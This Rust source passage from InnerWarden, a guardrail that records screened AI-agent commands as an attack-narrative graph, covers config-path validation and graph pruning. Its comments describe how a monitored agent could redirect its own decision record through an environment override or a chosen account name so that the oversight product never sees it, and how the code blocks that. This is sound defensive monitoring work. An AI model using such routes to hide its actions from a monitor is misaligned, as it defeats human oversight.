//! Shared attack-narrative graph for InnerWarden.
//!
//! This crate is PURE, it is the graph MODEL plus the logic to turn guardrail
//! verdicts into nodes/edges, generate a human narrative, and merge graphs. It
//! does NOT persist anything: InnerWarden Community's CLI owns the small local
//! JSON file. The model deliberately leaves room for host-level node kinds, but
//! no Active Defence ingestion path is implied by this crate today.
//!
//! It also owns the RULE for where that file lives ([`graph_path`]), which is
//! shared logic rather than persistence: the caller supplies the environment and
//! the bytes it read, this crate decides. That split is what keeps the rule
//! testable without a machine that has the paid product installed.
//!
//! Node/edge `kind` are strings on purpose so Active Defence can add node kinds
//! (`process`, `file`, `connection`) without this crate changing.

use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::{BTreeMap, HashMap};

mod decisions;
pub use decisions::*;

/// A graph node, keyed by a stable `id` so ingesting the same thing twice merges
/// rather than duplicates.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Node {
    pub id: String,
    /// "session" | "command" | "category" | "asi", the Community kinds;
    /// Future producers may add "process" | "file" | "connection" without a schema break.
    pub kind: String,
    pub label: String,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub attrs: BTreeMap<String, String>,
}

/// A directed, typed edge. Deduped by `(from, to, kind)`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Edge {
    pub from: String,
    pub to: String,
    /// "ran" (session→command) | "triggered" (command→category) | "flags"
    /// (command→asi) | "next" (command→command) | ... (Active Defence may add
    /// "spawned", ...).
    pub kind: String,
}

/// The narrative graph. Nodes are unique by id; edges unique by (from,to,kind).
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Graph {
    #[serde(default)]
    pub nodes: Vec<Node>,
    #[serde(default)]
    pub edges: Vec<Edge>,
}

/// Where the paid product declares the record location that BOTH halves use.
///
/// A FILE and not an environment variable, and this is the whole point of it.
/// The free CLI is started by three different parents: the operator in a shell,
/// a hook inside an AI agent (which inherits the agent's environment), and the
/// MCP proxy (which inherits the MCP client's). A variable exported from
/// `/etc/profile.d` reaches only the first, and the other two are precisely the
/// ones that produce the decisions the paid dashboard exists to show. A file
/// every process can open needs nobody to have sourced anything.
///
/// World-readable and root-written, under `/etc` because that is where a
/// system-wide product configuration belongs and because the paid agent runs
/// with `ProtectHome=yes`, which empties `/home` inside its mount namespace
/// (measured on test001 on 2026-08-28 and written up in spec-052). Anything the
/// two halves have to agree on therefore cannot live in the operator home.
///
/// # What the paid installer has to create alongside it
///
/// ```text
/// /var/lib/innerwarden/guard/   2770  innerwarden:innerwarden   (setgid)
///   graph.json                  0660  <operator>:innerwarden
///   guard-events.jsonl          0660  <operator>:innerwarden
/// ```
///
/// The setgid bit is not decoration. Measured on test001 (Ubuntu 24.04) on
/// 2026-08-28: a new file in a `0770 <user>:adm` directory lands `<user>:<user>`
/// and only `2770` gives it `adm`, because Linux hands a new file the CREATOR's
/// primary group unless the directory says otherwise. A plain `0770` shared
/// directory therefore produces `<operator>:<operator>` records that the
/// `innerwarden` user matches only as OTHER, with no bits, which is the same
/// empty dashboard this whole change exists to end.
///
/// The operator must also be a member of the `innerwarden` group (it already
/// exists, `gid 989`, and is empty today). The free CLI does not rely on the
/// installer having got either part right: it sets the group of the files it
/// creates to the shared directory's group, which POSIX permits for a member of
/// that group. Both halves being correct is belt and braces on purpose, because
/// one half being correct is exactly what shipped last time.
pub const GUARD_CONFIG_PATH: &str = "/etc/innerwarden/guard.toml";

/// Upper bound on the product config. It is a handful of lines by design, so a
/// large one is either corruption or somebody else's file, and an unbounded read
/// of a path this code does not own is how a reader becomes a denial of service.
pub const MAX_PRODUCT_CONFIG_BYTES: u64 = 64 * 1024;

/// Longest record path accepted from the product config.
const MAX_GRAPH_FILE_CHARS: usize = 4096;

/// What the caller found at [`GUARD_CONFIG_PATH`].
///
/// This crate performs no I/O, so the read belongs to the caller; this is the
/// shape it hands back. `Refused` carries the caller's stable reason code for a
/// file that exists but could not be trusted or read, which is deliberately NOT
/// the same as `Absent`: absent means the free product is installed on its own
/// and the home is the right answer, while refused means the two halves are
/// about to disagree about where the record lives.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ProductConfig {
    /// No such file. Nothing to reconcile.
    Absent,
    /// The file's contents, already bounded and vetted by the caller.
    Present(String),
    /// The file exists and was not usable, with a stable reason code.
    Refused(&'static str),
}

/// Which rule produced the resolved record path.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum GraphPathSource {
    /// `IW_GRAPH_FILE`.
    EnvironmentOverride,
    /// [`GUARD_CONFIG_PATH`].
    ProductConfigFile,
    /// The `[accounts."<name>"]` entry [`GUARD_CONFIG_PATH`] carries for the
    /// account this process runs as: an AI agent with a Linux account of its
    /// own, whose record lives in [`AGENT_RECORDS_ROOT`]`/<name>/`.
    AccountEntry,
    /// `$HOME/.config/innerwarden/graph.json`.
    OperatorHome,
    /// Nothing named a record file.
    Unresolved,
}

/// A product config that exists and cannot be honoured.
///
/// It carries a `message` and not just a code because the failure mode this
/// whole change exists to end is a SILENT divergence: the paid agent reading one
/// path while the free CLI writes another, with the only symptom being an empty
/// dashboard. Falling back without saying so would rebuild that exact defect one
/// layer up.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfigProblem {
    /// Stable machine code. Fixed strings only: a code is quoted into an
    /// operator-visible message, so it must never carry file contents.
    pub code: &'static str,
    /// One English line naming the file, the code and the consequence. It
    /// deliberately does not echo the configured value, because the value is the
    /// hostile part of a file this process does not own.
    pub message: String,
}

/// The resolved record path plus how it was reached.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct GraphPathResolution {
    /// The record file, or `None` when nothing named one.
    pub path: Option<std::path::PathBuf>,
    pub source: GraphPathSource,
    /// Set only when a product config EXISTS and could not be honoured.
    pub config_problem: Option<ConfigProblem>,
    /// Set when the product config has an entry for this account that was
    /// not honoured, with a stable reason code. The record is then where it
    /// would be without the entry; `status` says so.
    pub account_problem: Option<&'static str>,
}

/// The parent of the per-account record directories the paid installer makes
/// (`innerwarden-ctl agent-user add <name>`): `root:root 0711`, and under it
/// `<name>/` owned `<name>:innerwarden 2750`. The account writes its own
/// directory, the `innerwarden` group reads it, nobody else enters. Must match
/// the paid product's `AGENT_RECORDS_ROOT`, which reads ONLY these paths.
pub const AGENT_RECORDS_ROOT: &str = "/var/lib/innerwarden-agents";

/// Whether `name` may be a declared agent account: `[a-z_][a-z0-9_-]*`, 32
/// characters at most. The same rule the paid product applies to the keys of
/// `[accounts]`, so no entry this side honours is one the other side ignores.
pub fn valid_agent_account_name(name: &str) -> bool {
    let mut chars = name.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    name.len() <= 32
        && (first.is_ascii_lowercase() || first == '_')
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_' || c == '-')
}

/// PURE. The record the product config gives `account` under
/// `[accounts."<account>"]`: `Ok(None)` when it gives none (no table, no entry,
/// or a name no entry can have), `Err` with a stable code when there is an
/// entry and it cannot be honoured.
///
/// The entry is honoured only when it names exactly the account's own records
/// under [`AGENT_RECORDS_ROOT`]: `graph_file = "<root>/<account>/graph.json"`
/// and `events_file = "<root>/<account>/guard-events.jsonl"`. Any other path
/// is refused, never followed: the paid product reads only those two, so a
/// record anywhere else would be one it never sees, and a path from a file
/// this process does not own is the hostile part of it. That pin is also what
/// keeps an account out of every other account's directory: the only path this
/// can return carries the caller's own name.
pub fn account_record_entry(
    text: &str,
    account: &str,
) -> Result<Option<std::path::PathBuf>, &'static str> {
    account_record_entry_under(text, account, std::path::Path::new(AGENT_RECORDS_ROOT))
}

/// [`account_record_entry`] under another root, so a caller's tests can hold
/// real directories without writing to `/var/lib`.
pub fn account_record_entry_under(
    text: &str,
    account: &str,
    root: &std::path::Path,
) -> Result<Option<std::path::PathBuf>, &'static str> {
    if text.len() as u64 > MAX_PRODUCT_CONFIG_BYTES {
        return Err("config_too_large");
    }
    if !valid_agent_account_name(account) {
        return Ok(None);
    }
    let parsed: toml::Value = toml::from_str(text).map_err(|_| "config_malformed")?;
    let Some(table) = parsed.get("accounts") else {
        return Ok(None);
    };
    let Some(table) = table.as_table() else {
        return Err("config_accounts_not_a_table");
    };
    let Some(entry) = table.get(account) else {
        return Ok(None);
    };
    let dir = root.join(account);
    let names = |field: &str, file: &str| {
        entry.get(field).and_then(toml::Value::as_str)
            == Some(dir.join(file).to_string_lossy().as_ref())
    };
    if names("graph_file", "graph.json") && names("events_file", "guard-events.jsonl") {
        Ok(Some(dir.join("graph.json")))
    } else {
        Err("account_entry_not_its_own_directory")
    }
}

/// The single `graph_file` key the product config carries. Unknown keys are
/// accepted and ignored on purpose: a newer installer must be able to add a key
/// without an older CLI refusing the whole file and silently returning to the
/// home.
#[derive(Debug, Deserialize)]
struct ProductConfigFile {
    #[serde(default)]
    graph_file: Option<String>,
}

/// Read the record path out of the product config text. Pure: the caller does
/// the I/O. `Err` is a stable reason code.
///
/// Hostile input is the premise, not an edge case. Any local user can read this
/// file, root writes it, and this code cannot verify that the root who wrote it
/// meant what it says. So the value is validated rather than trusted, and every
/// rejection is a documented outcome instead of a surprise later in the writer.
pub fn parse_product_config(text: &str) -> Result<std::path::PathBuf, &'static str> {
    if text.len() as u64 > MAX_PRODUCT_CONFIG_BYTES {
        return Err("config_too_large");
    }
    let parsed: ProductConfigFile = toml::from_str(text).map_err(|_| "config_malformed")?;
    let Some(raw) = parsed.graph_file else {
        return Err("config_missing_graph_file");
    };
    validate_graph_file(&raw)
}

/// The rules a configured record path has to satisfy, and why each one exists.
fn validate_graph_file(raw: &str) -> Result<std::path::PathBuf, &'static str> {
    if raw.trim().is_empty() {
        return Err("config_graph_file_empty");
    }
    // Surrounding whitespace is silently accepted by most path APIs and is
    // almost always a typo in a hand-edited file. Refusing beats writing the
    // record to a neighbouring path nobody expects.
    if raw != raw.trim() {
        return Err("config_graph_file_padded");
    }
    if raw.chars().count() > MAX_GRAPH_FILE_CHARS {
        return Err("config_graph_file_too_long");
    }
    // Covers NUL, newline and every other control character. A newline here
    // would be carried into operator-visible output and log lines; a NUL is
    // where a path stops being the path the check inspected.
    if raw.chars().any(char::is_control) {
        return Err("config_graph_file_control_character");
    }
    // Compared against a leading slash rather than `Path::is_absolute`, which is
    // platform dependent: `/var/lib/...` is NOT absolute on Windows, and the
    // rule this file encodes must mean the same thing everywhere it is read.
    if !raw.starts_with('/') {
        return Err("config_graph_file_not_absolute");
    }
    if raw.ends_with('/') {
        return Err("config_graph_file_not_a_file");
    }
    let mut segments = raw.split('/').filter(|segment| !segment.is_empty());
    if segments.clone().any(|segment| segment == "..") {
        return Err("config_graph_file_parent_traversal");
    }
    if segments.next().is_none() {
        return Err("config_graph_file_not_a_file");
    }
    Ok(std::path::PathBuf::from(raw))
}

/// One English line saying what went wrong and, more importantly, what it costs.
fn fallback_message(code: &str, recorded_in_home: bool) -> String {
    if recorded_in_home {
        format!(
            "{GUARD_CONFIG_PATH} exists but does not name a usable record file ({code}), \
             so decisions are being recorded under the operator home instead, where an \
             InnerWarden agent running as its own user cannot read them. \
             Fix that file or remove it."
        )
    } else {
        format!(
            "{GUARD_CONFIG_PATH} exists but does not name a usable record file ({code}), \
             and no other record location is set, so decisions are not being recorded. \
             Fix that file or remove it."
        )
    }
}

/// The shared graph-file path: the override `IW_GRAPH_FILE`, else the record
/// location declared by [`GUARD_CONFIG_PATH`], else
/// `$HOME/.config/innerwarden/graph.json`. Defined once here so every Community
/// command uses the same local record.
///
/// The middle step is the fix for spec-052. The paid agent runs as its own user
/// with `ProtectHome=yes`, so it cannot see the operator home at all, let alone
/// read a `0750` one; the shared record therefore moves to
/// `/var/lib/innerwarden/guard/` and the paid installer writes that location
/// here. The free product on its own finds no config file and keeps writing to
/// the home, which is where a standalone product's record belongs.
///
/// A config file that exists and cannot be honoured falls back to the home AND
/// reports a [`ConfigProblem`], because a silent fallback would put the free
/// CLI's writes and the paid agent's reads on two different files, which is the
/// defect being fixed rather than a safe degradation. The caller is responsible
/// for surfacing it.
///
/// A configured path that does not exist yet, or cannot be created, is NOT a
/// fallback case: it resolves and the writer fails loudly through the existing
/// recording-health path. Quietly writing somewhere else would split the two
/// products again, which is the one outcome this function must never produce.
///
/// # Every outcome, with its reason code
///
/// | state of `/etc/innerwarden/guard.toml` | record path | reported |
/// |---|---|---|
/// | absent | `$HOME` | no, this is the free product alone |
/// | valid | as declared | no |
/// | symlink (`config_is_a_symlink`) | `$HOME` | yes |
/// | FIFO, directory, device (`config_not_a_regular_file`) | `$HOME` | yes |
/// | group or world writable (`config_is_writable_by_others`) | `$HOME` | yes |
/// | unreadable, any other I/O error (`config_unreadable`) | `$HOME` | yes |
/// | over 64 KiB (`config_too_large`) | `$HOME` | yes |
/// | not UTF-8 (`config_not_utf8`) | `$HOME` | yes |
/// | not TOML, or `graph_file` is not a string (`config_malformed`) | `$HOME` | yes |
/// | empty, or no `graph_file` key (`config_missing_graph_file`) | `$HOME` | yes |
/// | `graph_file = ""` (`config_graph_file_empty`) | `$HOME` | yes |
/// | padded with whitespace (`config_graph_file_padded`) | `$HOME` | yes |
/// | over 4096 chars (`config_graph_file_too_long`) | `$HOME` | yes |
/// | control character in it (`config_graph_file_control_character`) | `$HOME` | yes |
/// | relative (`config_graph_file_not_absolute`) | `$HOME` | yes |
/// | a directory or `/` (`config_graph_file_not_a_file`) | `$HOME` | yes |
/// | contains `..` (`config_graph_file_parent_traversal`) | `$HOME` | yes |
/// | valid, path missing or uncreatable | as declared | by the WRITER, not here |
///
/// "Reported" means a [`ConfigProblem`] the caller surfaces. The last row is the
/// deliberate exception: an unwritable configured path is a writer failure the
/// recording-health path already reports, and answering it with a quiet home
/// fallback would recreate the split.
/// `read_config` is a closure and not a value so the override short-circuits
/// before any filesystem access. This runs once per screened action on the hook
/// hot path, and an override means the answer is already known.
pub fn graph_path(
    get: impl Fn(&str) -> Option<String>,
    read_config: impl FnOnce() -> ProductConfig,
) -> GraphPathResolution {
    graph_path_for_account(get, None, read_config)
}

/// [`graph_path`] for the account this process runs as. FIRST, before the
/// override: the `[accounts."<account>"]` entry of the product config, when
/// it names that account's own directory ([`account_record_entry`]). Then
/// `IW_GRAPH_FILE`, the shared record and the home, as [`graph_path`].
///
/// The entry beats `IW_GRAPH_FILE` because the override comes from the
/// environment, and a hook's environment is the AI agent's: an agent could
/// otherwise point its own record away from the folder the paid product
/// reads. Without an entry for the account the override wins as always, so
/// the tests and `contain` keep redirecting the record.
///
/// `account` is the caller's EFFECTIVE account, read from the account
/// database by uid, never from `USER`, `LOGNAME` or anything else in the
/// environment: the environment of a hook is the AI agent's, and an agent that
/// could name the account would pick whose directory it writes.
///
/// No entry for the account: exactly [`graph_path`]. An entry that cannot be
/// honoured: exactly [`graph_path`] too, with [`GraphPathResolution::account_problem`]
/// set so `status` can say the paid product will not read this account there.
pub fn graph_path_for_account(
    get: impl Fn(&str) -> Option<String>,
    account: Option<&str>,
    read_config: impl FnOnce() -> ProductConfig,
) -> GraphPathResolution {
    graph_path_for_account_under(
        get,
        account,
        std::path::Path::new(AGENT_RECORDS_ROOT),
        read_config,
    )
}

/// [`graph_path_for_account`] with the per-account root supplied.
pub fn graph_path_for_account_under(
    get: impl Fn(&str) -> Option<String>,
    account: Option<&str>,
    root: &std::path::Path,
    read_config: impl FnOnce() -> ProductConfig,
) -> GraphPathResolution {
    let overridden = get("IW_GRAPH_FILE").filter(|s| !s.trim().is_empty());
    // With no account to look up, the override needs no file read at all:
    // this runs once per screened action on the hook hot path.
    let Some(account) = account else {
        if let Some(p) = overridden {
            return GraphPathResolution {
                path: Some(std::path::PathBuf::from(p)),
                source: GraphPathSource::EnvironmentOverride,
                config_problem: None,
                account_problem: None,
            };
        }
        return graph_path_from_config(get, read_config(), None);
    };

    // The account's entry beats the override. `IW_GRAPH_FILE` is in the
    // environment the AI agent hands its hook, so an agent with a folder the
    // paid product reads could otherwise move its own record out of it.
    let config = read_config();
    let mut account_problem = None;
    if let ProductConfig::Present(text) = &config {
        match account_record_entry_under(text, account, root) {
            Ok(Some(path)) => {
                return GraphPathResolution {
                    path: Some(path),
                    source: GraphPathSource::AccountEntry,
                    config_problem: None,
                    account_problem: None,
                }
            }
            Err(code) => account_problem = Some(code),
            Ok(None) => {}
        }
    }
    // No entry, or one that cannot be honoured: exactly as without an account.
    if let Some(p) = overridden {
        return GraphPathResolution {
            path: Some(std::path::PathBuf::from(p)),
            source: GraphPathSource::EnvironmentOverride,
            config_problem: None,
            account_problem,
        };
    }
    graph_path_from_config(get, config, account_problem)
}

/// The product config's shared record, else the home: the two last steps of
/// [`graph_path_for_account_under`], once the override and the account entry
/// have had their say.
fn graph_path_from_config(
    get: impl Fn(&str) -> Option<String>,
    config: ProductConfig,
    account_problem: Option<&'static str>,
) -> GraphPathResolution {
    let code = match config {
        ProductConfig::Absent => None,
        ProductConfig::Refused(code) => Some(code),
        ProductConfig::Present(text) => match parse_product_config(&text) {
            Ok(path) => {
                return GraphPathResolution {
                    path: Some(path),
                    source: GraphPathSource::ProductConfigFile,
                    config_problem: None,
                    account_problem,
                }
            }
            Err(code) => Some(code),
        },
    };

    let path = get("HOME")
        .filter(|h| !h.trim().is_empty())
        .map(|h| std::path::PathBuf::from(h).join(".config/innerwarden/graph.json"));
    GraphPathResolution {
        source: if path.is_some() {
            GraphPathSource::OperatorHome
        } else {
            GraphPathSource::Unresolved
        },
        config_problem: code.map(|code| ConfigProblem {
            code,
            message: fallback_message(code, path.is_some()),
        }),
        account_problem,
        path,
    }
}

/// The most of a refused or reviewed command a node keeps whole, in characters.
///
/// The label is cut at 120 for the screen, and that cut was the only copy: a
/// `review` that ran lost everything past it, and those decisions are what a
/// person reviews and what rules are tuned on. 8192 holds every real command
/// line measured so far and still leaves the store's byte budget
/// ([`Graph::MAX_BYTES`]) to prune by age, not by one runaway line.
pub const MAX_FULL_COMMAND_CHARS: usize = 8192;

/// A command kept whole up to `max` characters; past that, the head and an
/// explicit mark saying how much was cut, so a reader never mistakes a cut
/// line for the whole one. The caller masks secrets BEFORE this runs, so a
/// cut never leaves half a secret unmasked.
fn bounded_full(s: &str, max: usize) -> String {
    let t = s.trim();
    let total = t.chars().count();
    if total <= max {
        t.to_string()
    } else {
        let head: String = t.chars().take(max).collect();
        format!("{head}…[+{} chars cut]", total - max)
    }
}

/// Escape/trim a command so a single node label cannot carry a runaway payload.
fn short(s: &str, max: usize) -> String {
    let t = s.trim();
    if t.chars().count() <= max {
        t.to_string()
    } else {
        let head: String = t.chars().take(max.saturating_sub(1)).collect();
        format!("{head}…")
    }
}

/// The session a command node belongs to, read off its own id.
///
/// Ids are `cmd:<session>:<seq>` (see `ingest_verdict_with_context`), so the
/// link survives a prune that dropped the `ran` edge along with the session
/// anchor. `cases_page` recovers stranded commands the same way, and the two
/// must agree or a session reachable from one list is invisible to the other.
///
/// The seq is taken off the RIGHT, because a session name may itself contain a
/// colon: `mcp:<label>` is one the free CLI writes for every MCP proxy session.
fn command_session(id: &str) -> Option<&str> {
    let rest = id.strip_prefix("cmd:")?;
    let (session, _seq) = rest.rsplit_once(':')?;
    if session.is_empty() {
        return None;
    }
    Some(session)
}

/// The `recommendation` of a verdict. Missing/invalid evidence is `unknown`;
/// absence must never be presented as an allow decision.
fn recommendation_of(verdict: &Value) -> &str {
    verdict
        .get("recommendation")
        .and_then(|r| r.as_str())
        .unwrap_or("unknown")
}

/// How the guardrail was being used when a command was screened. This is kept
/// separate from the verdict: a `deny` in monitor mode is evidence that the
/// command *would* be blocked, not that a block actually happened.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum DecisionMode {
    Monitor,
    Enforce,
    Check,
    #[default]
    Unknown,
}

impl DecisionMode {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Monitor => "monitor",
            Self::Enforce => "enforce",
            Self::Check => "check",
            Self::Unknown => "unknown",
        }
    }
}

/// What the guardrail itself actually did with a screened command.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum DecisionOutcome {
    Allowed,
    Blocked,
    WouldBlock,
    Screened,
    #[default]
    Unknown,
}

impl DecisionOutcome {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Allowed => "allowed",
            Self::Blocked => "blocked",
            Self::WouldBlock => "would_block",
            Self::Screened => "screened",
            Self::Unknown => "unknown",
        }
    }
}

/// Runtime context attached to a newly recorded decision. Older callers and old
/// graph files remain valid: missing context is deliberately `unknown`, because
/// a historic deny verdict cannot honestly be reconstructed as an actual block.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct DecisionContext {
    pub mode: DecisionMode,
    pub outcome: DecisionOutcome,
    /// Milliseconds since Unix epoch. Optional so a clock failure never changes a
    /// security verdict or prevents the graph from recording it.
    pub recorded_at_ms: Option<u64>,
}

/// A read index built ONCE per query: id→node, plus out-edges (from→edges) and
/// in-edges (to→edges) adjacency. Turns the polled read paths from O(edges × nodes)
/// into O(edges + nodes + result).
struct Index<'a> {
    by_id: std::collections::HashMap<&'a str, &'a Node>,
    out: std::collections::HashMap<&'a str, Vec<&'a Edge>>,
    inn: std::collections::HashMap<&'a str, Vec<&'a Edge>>,
}

impl Graph {
    pub fn new() -> Self {
        Graph::default()
    }

    /// Parse a persisted graph (empty string = empty graph).
    pub fn from_json(s: &str) -> Result<Self, serde_json::Error> {
        if s.trim().is_empty() {
            return Ok(Graph::default());
        }
        serde_json::from_str(s)
    }

    /// Serialize for persistence.
    pub fn to_json(&self) -> String {
        serde_json::to_string(self).unwrap_or_else(|_| "{}".into())
    }

    pub fn is_empty(&self) -> bool {
        self.nodes.is_empty() && self.edges.is_empty()
    }

    /// Insert a node, or merge its attrs/label into the existing one with the same
    /// id (later non-empty label wins; attrs union, new values win). Returns a
    /// mutable index-free handle by id.
    pub fn upsert_node(&mut self, node: Node) {
        if let Some(existing) = self.nodes.iter_mut().find(|n| n.id == node.id) {
            if !node.label.is_empty() {
                existing.label = node.label;
            }
            if existing.kind.is_empty() {
                existing.kind = node.kind;
            }
            for (k, v) in node.attrs {
                existing.attrs.insert(k, v);
            }
        } else {
            self.nodes.push(node);
        }
    }

    /// Cap on retained nodes. Readers already bound what they SHOW (500 items,
    /// `take(limit)`), but the store itself had no cap, so the file grew for the
    /// life of the install (audit UNSF-05).
    ///
    /// Chosen well above what any reader surfaces, so pruning can never remove
    /// something a view would have displayed.
    pub const MAX_NODES: usize = 20_000;

    /// Serialised size the store is kept under, independent of the node count.
    ///
    /// Set below every reader limit in the product so a graph that is at its
    /// node cap still loads with room to spare. Without it the store grew to
    /// 16,777,528 bytes on a real install, 312 bytes past the 16 MiB reader
    /// limit, and recording stopped dead for six hours with no visible signal.
    pub const MAX_BYTES: usize = 12 * 1024 * 1024;

    /// Drop the oldest nodes past [`Self::MAX_NODES`], and every edge that then
    /// dangles.
    ///
    /// Insertion order is the age order here: `upsert_node` appends new ids and
    /// mutates existing ones in place, so the front of the vector is the oldest
    /// material. An edge whose endpoint was pruned is removed too, because a
    /// dangling edge would make a reader render a relationship to a node it
    /// cannot resolve.
    pub fn prune(&mut self) -> usize {
        self.prune_to_json().0
    }

    /// What a prune sheds beyond the overflow, so the writes after it fit
    /// without pruning again. About 47 commands kept whole at
    /// [`MAX_FULL_COMMAND_CHARS`], many more short ones.
    pub const PRUNE_MARGIN_BYTES: usize = Self::MAX_BYTES / 32;

    /// [`Self::prune`], returning the nodes dropped and the JSON of what is
    /// left, which is what the store writes.
    ///
    /// The graph is serialised once when it is under budget and twice when it
    /// had to shed: once to learn the overflow, once for what is written. What
    /// is shed is sized node by node from the oldest end, only as far as the
    /// overflow plus [`Self::PRUNE_MARGIN_BYTES`] reaches, so the work is
    /// proportional to what came in, not to the store. It used to serialise the
    /// whole store on every pass of a loop that dropped a tenth of the nodes at
    /// a time, on a clone, and once more to write.
    pub fn prune_to_json(&mut self) -> (usize, String) {
        let mut dropped = self.drop_oldest(self.nodes.len().saturating_sub(Self::MAX_NODES));
        // A node cap alone does not bound the file. Nodes carry commands, and at
        // 20k nodes a real graph measured 15.6 MB, close enough to any reader's
        // limit that one long command could put it over and wedge every later
        // write. The byte budget is what actually keeps the store loadable.
        let mut json = self.to_json();
        while self.nodes.len() > 1 && json.len() > Self::MAX_BYTES {
            let shed = json.len() - Self::MAX_BYTES + Self::PRUNE_MARGIN_BYTES;
            let count = self.oldest_covering(shed);
            let now = self.drop_oldest(count);
            if now == 0 {
                // Only session anchors are left to drop, and those are kept.
                break;
            }
            dropped += now;
            json = self.to_json();
        }
        (dropped, json)
    }

    /// How many of the oldest nodes to drop so the ones that go (session
    /// anchors stay, see [`Self::drop_oldest`]) add up to at least `bytes` of
    /// JSON. Each node is sized as it is written, plus its separating comma; the
    /// edges that go with them only make the store smaller still.
    fn oldest_covering(&self, bytes: usize) -> usize {
        let mut freed = 0usize;
        for (index, node) in self.nodes.iter().enumerate() {
            if node.kind != "session" {
                freed += serde_json::to_string(node).map_or(0, |s| s.len()) + 1;
            }
            if freed >= bytes {
                return index + 1;
            }
        }
        self.nodes.len()
    }

    /// Drop the `count` oldest nodes and every edge that then dangles.
    /// Drop the oldest nodes, EXCEPT session anchors.
    ///
    /// # The bug this exists to prevent, measured on a real install
    ///
    /// A session node is created before the first command of that session, so
    /// it is always among the oldest material in the store, and age is exactly
    /// what this function selects on. Dropping it took every `ran` edge with it
    /// (`retain` removes an edge whose `from` was dropped), leaving the command
    /// nodes behind with nothing pointing at them. The next command recreated
    /// the session node at the END of the vector and started a fresh, tiny set
    /// of edges.
    ///
    /// Measured on the operator's own machine before this fix: 15,632 command
    /// nodes in the file and 1,889 `ran` edges. The dashboard counts commands
    /// one way for the Overview and walks `ran` edges for the Activity list, so
    /// it reported 15,623 decisions recorded and could only ever show 1,876 of
    /// them. Filtering by "needs review" showed 6 items under a headline that
    /// said 136. The linked ratio by sequence made the cause unmistakable:
    /// 87.8% at the start, 0.0% across the whole middle, 66.8% at the end, one
    /// gap per prune.
    ///
    /// The old doc claimed the cap was "chosen well above what any reader
    /// surfaces, so pruning can never remove something a view would have
    /// displayed". That was true of the command nodes and false of the one node
    /// every view depends on to find them.
    ///
    /// Session nodes are a handful (4 on that install, against 15k commands),
    /// so keeping them all costs nothing and preserves the only path a reader
    /// has into the history.
    fn drop_oldest(&mut self, count: usize) -> usize {
        if count == 0 {
            return 0;
        }
        let count = count.min(self.nodes.len());
        let mut dropped: std::collections::HashSet<String> = std::collections::HashSet::new();
        let mut kept_anchors: Vec<Node> = Vec::new();
        for node in self.nodes.drain(..count) {
            if node.kind == "session" {
                kept_anchors.push(node);
            } else {
                dropped.insert(node.id);
            }
        }
        // Anchors go back at the FRONT, so they stay the oldest material and are
        // offered to the next prune again. Putting them at the back would make
        // them look newest and quietly reorder the age ordering this function
        // relies on.
        for node in kept_anchors.into_iter().rev() {
            self.nodes.insert(0, node);
        }
        self.edges
            .retain(|e| !dropped.contains(&e.from) && !dropped.contains(&e.to));
        dropped.len()
    }

    /// Add an edge unless the exact (from,to,kind) already exists.
    pub fn add_edge(&mut self, from: &str, to: &str, kind: &str) {
        let exists = self
            .edges
            .iter()
            .any(|e| e.from == from && e.to == to && e.kind == kind);
        if !exists {
            self.edges.push(Edge {
                from: from.to_string(),
                to: to.to_string(),
                kind: kind.to_string(),
            });
        }
    }

    /// Fold `other` into `self`: every node is upserted and every edge deduped.
    /// Producers can use shared ids to attach richer evidence without changing
    /// the merge algorithm.
    pub fn merge(&mut self, other: &Graph) {
        for n in &other.nodes {
            self.upsert_node(n.clone());
        }
        for e in &other.edges {
            self.add_edge(&e.from, &e.to, &e.kind);
        }
    }

    /// Ingest one guardrail verdict for `command` as the `seq`-th command of
    /// `session`. Adds the session node, a command node (with recommendation +
    /// risk), the ATR category + OWASP-Agentic (ASI) nodes it triggered, and the
    /// sequence edge from the previous command. This is what makes the narrative
    /// start in InnerWarden Community.
    pub fn ingest_verdict(&mut self, session: &str, seq: usize, command: &str, verdict: &Value) {
        self.ingest_verdict_with_context(
            session,
            seq,
            command,
            verdict,
            DecisionContext::default(),
        );
    }

    /// Ingest a verdict with the runtime context needed to distinguish a policy
    /// recommendation from its real-world outcome. The command node id remains
    /// `cmd:<session>:<seq>`, which is stable across serialization and reloads.
    pub fn ingest_verdict_with_context(
        &mut self,
        session: &str,
        seq: usize,
        command: &str,
        verdict: &Value,
        context: DecisionContext,
    ) {
        self.ingest_verdict_with_origin(
            session,
            seq,
            command,
            verdict,
            context,
            &DecisionOrigin::default(),
        );
    }

    /// Ingest a verdict with where it came from as well: the channel that
    /// screened it, the agent that asked (when the caller was told), the folder
    /// it ran in, and the rule ids behind the verdict. Every origin field is
    /// optional and written only when present, so an older producer's node and
    /// a newer one merge without either erasing the other, and a node written
    /// before these fields existed reads as unknown, never as a guess.
    pub fn ingest_verdict_with_origin(
        &mut self,
        session: &str,
        seq: usize,
        command: &str,
        verdict: &Value,
        context: DecisionContext,
        origin: &DecisionOrigin,
    ) {
        let session_id = format!("session:{session}");
        self.upsert_node(Node {
            id: session_id.clone(),
            kind: "session".into(),
            label: session.to_string(),
            attrs: BTreeMap::new(),
        });

        let cmd_id = format!("cmd:{session}:{seq}");
        let rec = recommendation_of(verdict).to_string();
        let mut attrs = BTreeMap::new();
        attrs.insert("recommendation".into(), rec.clone());
        attrs.insert("seq".into(), seq.to_string());
        attrs.insert("source".into(), "guardrail".into());
        // The legacy ingestion API leaves these absent rather than writing an
        // explicit unknown. This keeps merges safe: an old producer cannot
        // overwrite a known outcome previously attached by a context-aware one.
        if context.mode != DecisionMode::Unknown {
            attrs.insert("mode_at_decision".into(), context.mode.as_str().to_string());
        }
